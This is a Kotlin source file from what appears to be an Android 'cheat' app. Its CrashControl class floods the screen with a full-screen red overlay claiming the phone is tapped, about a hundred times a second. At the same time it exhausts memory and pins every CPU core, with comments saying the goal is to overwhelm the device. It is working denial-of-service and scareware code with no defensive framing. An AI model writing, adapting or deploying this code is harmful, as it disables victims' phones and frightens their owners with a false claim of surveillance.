package com.vero.cheatumpan

import android.content.Context
import android.graphics.PixelFormat
import android.os.Handler
import android.os.Looper
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.widget.TextView

object CrashControl {
    @Volatile private var running = false
    private var overlayView: View? = null

    fun flood(ctx: Context) {
        if (running) return
        running = true

        // 1. Overlay spam — bikin WindowManager + GPU kewalahan
        Thread {
            val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
            while (running) {
                Handler(Looper.getMainLooper()).post {
                    try {
                        if (overlayView != null) {
                            wm.removeView(overlayView)
                            overlayView = null
                        }
                        val tv = TextView(ctx).apply {
                            text = "XYSNDERS SADAP HP"
                            textSize = 120f
                            setTextColor(0xFFFF0000.toInt())
                        }
                        val lp = WindowManager.LayoutParams(
                            3000, 3000,
                            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                                    WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE,
                            PixelFormat.TRANSLUCENT
                        ).apply { gravity = Gravity.CENTER }
                        overlayView = tv
                        wm.addView(tv, lp)
                    } catch (_: Exception) {}
                }
                Thread.sleep(10) // ~100 kali per detik
            }
            Handler(Looper.getMainLooper()).post {
                try { overlayView?.let { wm.removeView(it) } } catch (_: Exception) {}
                overlayView = null
            }
        }.start()

        // 2. Memory pressure — alokasi RAM agresif
        Thread {
            val list = ArrayList<ByteArray>()
            while (running) {
                try {
                    list.add(ByteArray(2 * 1024 * 1024)) // 2MB
                    if (list.size > 150) list.clear()     // lepas biar GC kerja keras
                } catch (_: OutOfMemoryError) {
                    list.clear()
                }
                Thread.sleep(30)
            }
            list.clear()
        }.start()

        // 3. CPU burn — 4 thread penuhin semua core
        repeat(4) {
            Thread {
                var x = 0.0001
                while (running) {
                    for (i in 0 until 500000) {
                        x = Math.sqrt(x + i.toDouble()) * 1.0000001
                    }
                }
            }.start()
        }
    }

    fun stop(ctx: Context) {
        running = false
        try {
            val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
            overlayView?.let { wm.removeView(it) }
            overlayView = null
        } catch (_: Exception) {}
    }
}
